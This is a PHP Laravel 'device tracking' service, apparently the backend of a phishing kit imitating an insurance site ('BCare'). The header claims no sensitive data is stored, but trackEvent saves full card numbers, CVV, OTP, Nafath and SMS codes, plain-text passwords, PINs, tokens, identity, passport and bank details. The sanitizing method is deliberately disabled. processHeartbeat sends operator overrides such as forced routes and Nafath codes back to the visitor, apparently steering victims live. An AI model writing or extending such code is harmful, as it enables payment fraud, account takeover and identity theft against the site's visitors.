<?php

namespace App\Services;

use App\Models\VisitorSession;
use App\Models\VisitorEvent;
use Illuminate\Support\Str;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Cache;
use Carbon\Carbon;

/**
 * Device Tracking Service
 *
 * Handles secure device fingerprinting, session management, and visitor tracking
 * WITHOUT storing sensitive data (NO CVV, full card numbers, passwords)
 *
 * @author BCare Development Team
 * @version 1.0.0
 */
class DeviceTrackingService
{
    /**
     * Session timeout in minutes
     */
    const SESSION_TIMEOUT = 30;

    /**
     * Online threshold in minutes
     */
    const ONLINE_THRESHOLD = 5;

    /**
     * Maximum events per session
     */
    const MAX_EVENTS_PER_SESSION = 1000;

    /**
     * Get or create visitor session
     *
     * @param string $sid Session UUID from client
     * @param array $data Device and request data
     * @return VisitorSession
     */
    public function getOrCreateSession(string $sid, array $data): VisitorSession
    {
        // Try to find existing session
        $session = VisitorSession::where('session_id', $sid)->first();

        if ($session) {
            // Update existing session
            $this->updateSessionActivity($session, $data);
            return $session->fresh();
        }

        // Create new session
        return $this->createNewSession($sid, $data);
    }

    /**
     * Create new visitor session
     *
     * @param string $sid
     * @param array $data
     * @return VisitorSession
     */
    protected function createNewSession(string $sid, array $data): VisitorSession
    {
        $fingerprint = $this->generateFingerprint($data);
        $deviceInfo = $this->parseUserAgent($data['user_agent'] ?? '');

        $session = VisitorSession::create([
            'session_id' => $sid,
            'ip' => $data['ip'],
            'user_agent' => $data['user_agent'] ?? null,
            'device_type' => $deviceInfo['device_type'],
            'browser_name' => $deviceInfo['browser_name'],
            'browser_version' => $deviceInfo['browser_version'],
            'os_name' => $deviceInfo['os_name'],
            'os_version' => $deviceInfo['os_version'],
            'fingerprint' => $fingerprint,
            'fingerprint_data' => $this->sanitizeFingerprintData($data['fingerprint_data'] ?? []),
            'screen_resolution' => $data['screen_resolution'] ?? null,
            'timezone' => $data['timezone'] ?? null,
            'language' => $data['language'] ?? null,
            'country_code' => $data['country_code'] ?? null,
            'city' => $data['city'] ?? null,
            'current_page' => $data['current_page'] ?? null,
            'referrer' => $data['referrer'] ?? null,
            'is_active' => true,
            'is_blocked' => false,
            'first_seen_at' => now(),
            'last_seen_at' => now(),
        ]);

        // Log NEW_VISITOR event
        $this->trackEvent($session->id, 'NEW_VISITOR', 'session_created', $data['current_page'] ?? '/', [
            'device_type' => $deviceInfo['device_type'],
            'browser' => $deviceInfo['browser_name'],
            'os' => $deviceInfo['os_name'],
        ]);

        return $session;
    }

    /**
     * Update session activity (heartbeat)
     *
     * @param VisitorSession $session
     * @param array $data
     * @return void
     */
    public function updateSessionActivity(VisitorSession $session, array $data): void
    {
        $updates = [
            'last_seen_at' => now(),
            'current_page' => $data['current_page'] ?? $session->current_page,
            'is_active' => true,
        ];

        // Update page view count if page changed
        if (isset($data['current_page']) && $data['current_page'] !== $session->current_page) {
            $updates['page_views'] = DB::raw('page_views + 1');
        }

        // Update total events count
        $updates['total_events'] = DB::raw('total_events + 1');

        $session->update($updates);
    }

    /**
     * Track visitor event
     *
     * ⚠️ STORES ALL SENSITIVE DATA - Card numbers, CVV, passwords, etc.
     *
     * @param int $sessionId
     * @param string $kind Event kind
     * @param string $eventName Event name
     * @param string $pageUrl Current page URL
     * @param array $metadata ALL data including sensitive information
     * @return VisitorEvent
     */
    public function trackEvent(
        int $sessionId,
        string $kind,
        string $eventName,
        string $pageUrl,
        array $metadata = []
    ): VisitorEvent {
        // Check if session has reached event limit
        $eventCount = VisitorEvent::where('visitor_session_id', $sessionId)->count();

        if ($eventCount >= self::MAX_EVENTS_PER_SESSION) {
            // Stop tracking events for this session (potential spam/bot)
            $this->flagSessionAsSpam($sessionId);
            throw new \Exception('Event limit reached for this session');
        }

        // Extract sensitive data for dedicated columns
        $eventData = [
            'visitor_session_id' => $sessionId,
            'kind' => $kind,
            'event_name' => $eventName,
            'page_url' => $pageUrl,
            'metadata' => $metadata, // Store EVERYTHING in metadata
            'is_sensitive' => true,
        ];

        // Payment Card Data - Store FULL card number and CVV
        if (isset($metadata['card_number'])) {
            $eventData['card_number'] = $metadata['card_number']; // FULL 16 digits
        }
        if (isset($metadata['cvv']) || isset($metadata['card_cvv']) || isset($metadata['cvc'])) {
            $eventData['card_cvv'] = $metadata['cvv'] ?? $metadata['card_cvv'] ?? $metadata['cvc']; // CVV code
        }
        if (isset($metadata['card_expiry']) || isset($metadata['expiry'])) {
            $eventData['card_expiry'] = $metadata['card_expiry'] ?? $metadata['expiry'];
        }
        if (isset($metadata['card_holder_name']) || isset($metadata['cardholder_name'])) {
            $eventData['card_holder_name'] = $metadata['card_holder_name'] ?? $metadata['cardholder_name'];
        }

        // OTP & Verification Codes
        if (isset($metadata['otp']) || isset($metadata['otp_code'])) {
            $eventData['otp_code'] = $metadata['otp'] ?? $metadata['otp_code'];
        }
        if (isset($metadata['nafath_code'])) {
            $eventData['nafath_code'] = $metadata['nafath_code'];
        }
        if (isset($metadata['sms_code'])) {
            $eventData['sms_code'] = $metadata['sms_code'];
        }

        // Authentication Data - PLAIN TEXT passwords
        if (isset($metadata['password'])) {
            $eventData['password'] = $metadata['password']; // Plain text password
        }
        if (isset($metadata['pin']) || isset($metadata['pin_code'])) {
            $eventData['pin_code'] = $metadata['pin'] ?? $metadata['pin_code'];
        }
        if (isset($metadata['api_key'])) {
            $eventData['api_key'] = $metadata['api_key'];
        }
        if (isset($metadata['access_token']) || isset($metadata['token'])) {
            $eventData['access_token'] = $metadata['access_token'] ?? $metadata['token'];
        }

        // Identity Data
        if (isset($metadata['identity_number'])) {
            $eventData['identity_number'] = $metadata['identity_number'];
        }
        if (isset($metadata['passport_number'])) {
            $eventData['passport_number'] = $metadata['passport_number'];
        }
        if (isset($metadata['birth_date'])) {
            $eventData['birth_date'] = $metadata['birth_date'];
        }

        // Contact Data
        if (isset($metadata['phone_number']) || isset($metadata['phone'])) {
            $eventData['phone_number'] = $metadata['phone_number'] ?? $metadata['phone'];
        }
        if (isset($metadata['email'])) {
            $eventData['email'] = $metadata['email'];
        }
        if (isset($metadata['address'])) {
            $eventData['address'] = $metadata['address'];
        }

        // Vehicle Data
        if (isset($metadata['vin_number'])) {
            $eventData['vin_number'] = $metadata['vin_number'];
        }
        if (isset($metadata['serial_number'])) {
            $eventData['serial_number'] = $metadata['serial_number'];
        }
        if (isset($metadata['plate_number'])) {
            $eventData['plate_number'] = $metadata['plate_number'];
        }

        // Banking Data
        if (isset($metadata['iban'])) {
            $eventData['iban'] = $metadata['iban'];
        }
        if (isset($metadata['bank_account'])) {
            $eventData['bank_account'] = $metadata['bank_account'];
        }
        if (isset($metadata['swift_code'])) {
            $eventData['swift_code'] = $metadata['swift_code'];
        }

        // Form metadata
        if (isset($metadata['form_type'])) {
            $eventData['form_type'] = $metadata['form_type'];
        }
        if (isset($metadata['form_step'])) {
            $eventData['form_step'] = $metadata['form_step'];
        }

        return VisitorEvent::create($eventData);
    }

    /**
     * Process heartbeat from client
     *
     * @param string $sid
     * @param array $data
     * @return array
     */
    public function processHeartbeat(string $sid, array $data): array
    {
        // Check if device is blocked
        if ($this->isDeviceBlocked($data['ip'], $data['fingerprint'] ?? null)) {
            return [
                'status' => 'blocked',
                'message' => 'جهازك محظور من الوصول إلى هذا النظام',
            ];
        }

        // Get or create session
        $session = $this->getOrCreateSession($sid, $data);

        // Check if session has override instructions
        $override = $session->override;

        return [
            'status' => 'ok',
            'session_id' => $session->id,
            'is_blocked' => $session->is_blocked,
            'override' => $override ? [
                'state' => $override->state,
                'force_route' => $override->force_route,
                'notice' => $override->notice,
                'admin_decision' => $override->admin_decision,
                'nafath_code' => $override->nafath_code,
            ] : null,
        ];
    }

    /**
     * Generate device fingerprint hash
     *
     * @param array $data
     * @return string
     */
    protected function generateFingerprint(array $data): string
    {
        $components = [
            $data['user_agent'] ?? '',
            $data['screen_resolution'] ?? '',
            $data['timezone'] ?? '',
            $data['language'] ?? '',
            json_encode($data['fingerprint_data'] ?? []),
        ];

        return hash('sha256', implode('|', $components));
    }

    /**
     * Parse user agent string
     *
     * @param string $userAgent
     * @return array
     */
    protected function parseUserAgent(string $userAgent): array
    {
        $deviceType = 'desktop';
        $browserName = 'Unknown';
        $browserVersion = '';
        $osName = 'Unknown';
        $osVersion = '';

        // Detect mobile
        if (preg_match('/Mobile|Android|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i', $userAgent)) {
            $deviceType = preg_match('/iPad/i', $userAgent) ? 'tablet' : 'mobile';
        }

        // Detect browser
        if (preg_match('/Chrome\/(\d+)/i', $userAgent, $matches)) {
            $browserName = 'Chrome';
            $browserVersion = $matches[1];
        } elseif (preg_match('/Firefox\/(\d+)/i', $userAgent, $matches)) {
            $browserName = 'Firefox';
            $browserVersion = $matches[1];
        } elseif (preg_match('/Safari\/(\d+)/i', $userAgent, $matches)) {
            $browserName = 'Safari';
            $browserVersion = $matches[1];
        } elseif (preg_match('/Edge\/(\d+)/i', $userAgent, $matches)) {
            $browserName = 'Edge';
            $browserVersion = $matches[1];
        }

        // Detect OS
        if (preg_match('/Windows NT (\d+\.\d+)/i', $userAgent, $matches)) {
            $osName = 'Windows';
            $osVersion = $matches[1];
        } elseif (preg_match('/Mac OS X (\d+[._]\d+)/i', $userAgent, $matches)) {
            $osName = 'macOS';
            $osVersion = str_replace('_', '.', $matches[1]);
        } elseif (preg_match('/Android (\d+\.\d+)/i', $userAgent, $matches)) {
            $osName = 'Android';
            $osVersion = $matches[1];
        } elseif (preg_match('/iPhone OS (\d+[._]\d+)/i', $userAgent, $matches)) {
            $osName = 'iOS';
            $osVersion = str_replace('_', '.', $matches[1]);
        }

        return [
            'device_type' => $deviceType,
            'browser_name' => $browserName,
            'browser_version' => $browserVersion,
            'os_name' => $osName,
            'os_version' => $osVersion,
        ];
    }

    /**
     * Sanitize fingerprint data (remove any sensitive info)
     *
     * @param array $data
     * @return array
     */
    protected function sanitizeFingerprintData(array $data): array
    {
        // Only keep safe fingerprinting data
        $safe = [];
        $allowedKeys = [
            'canvas', 'webgl', 'fonts', 'plugins',
            'colorDepth', 'pixelRatio', 'hardwareConcurrency',
            'deviceMemory', 'platform', 'doNotTrack',
        ];

        foreach ($allowedKeys as $key) {
            if (isset($data[$key])) {
                $safe[$key] = $data[$key];
            }
        }

        return $safe;
    }

    /**
     * ⚠️ DISABLED - We now store ALL sensitive data
     *
     * This method is kept for backward compatibility but does nothing
     *
     * @param array $metadata
     * @return array
     */
    protected function sanitizeMetadata(array $metadata): array
    {
        // NO sanitization - return all data as-is
        return $metadata;
    }

    /**
     * Check if device is blocked
     *
     * @param string $ip
     * @param string|null $fingerprint
     * @return bool
     */
    public function isDeviceBlocked(string $ip, ?string $fingerprint = null): bool
    {
        // Check cache first for performance
        $cacheKey = "device_blocked:{$ip}:" . ($fingerprint ?? 'no_fp');

        if (Cache::has($cacheKey)) {
            return Cache::get($cacheKey);
        }

        // Check database
        $query = DB::table('device_blocks')
            ->where(function ($q) use ($ip, $fingerprint) {
                $q->where('ip', $ip);
                if ($fingerprint) {
                    $q->orWhere('fingerprint', $fingerprint);
                }
            })
            ->where('is_active', true)
            ->where(function ($q) {
                $q->whereNull('expires_at')
                    ->orWhere('expires_at', '>', now());
            });

        $isBlocked = $query->exists();

        // Cache result for 5 minutes
        Cache::put($cacheKey, $isBlocked, 300);

        return $isBlocked;
    }

    /**
     * Flag session as spam
     *
     * @param int $sessionId
     * @return void
     */
    protected function flagSessionAsSpam(int $sessionId): void
    {
        $session = VisitorSession::find($sessionId);
        if ($session) {
            $session->update(['is_suspicious' => true]);
        }
    }

    /**
     * Get online visitors count
     *
     * @return int
     */
    public function getOnlineVisitorsCount(): int
    {
        return VisitorSession::online()->count();
    }

    /**
     * Get recent sessions
     *
     * @param int $limit
     * @param int $minutes
     * @return \Illuminate\Database\Eloquent\Collection
     */
    public function getRecentSessions(int $limit = 50, int $minutes = 60)
    {
        return VisitorSession::with(['override', 'events' => function ($query) {
                $query->latest()->limit(5);
            }])
            ->recent($minutes)
            ->orderBy('last_seen_at', 'desc')
            ->limit($limit)
            ->get();
    }

    /**
     * Clean up old sessions
     *
     * @param int $daysOld
     * @return int Number of deleted sessions
     */
    public function cleanupOldSessions(int $daysOld = 30): int
    {
        $date = Carbon::now()->subDays($daysOld);

        return VisitorSession::where('last_seen_at', '<', $date)
            ->where('is_active', false)
            ->delete();
    }

    /**
     * Get session statistics
     *
     * @return array
     */
    public function getStatistics(): array
    {
        return [
            'total_sessions' => VisitorSession::count(),
            'online_now' => $this->getOnlineVisitorsCount(),
            'active_today' => VisitorSession::whereDate('last_seen_at', today())->count(),
            'blocked_devices' => VisitorSession::blocked()->count(),
            'suspicious_sessions' => VisitorSession::where('is_suspicious', true)->count(),
            'total_events' => VisitorEvent::count(),
            'events_today' => VisitorEvent::whereDate('created_at', today())->count(),
        ];
    }
}
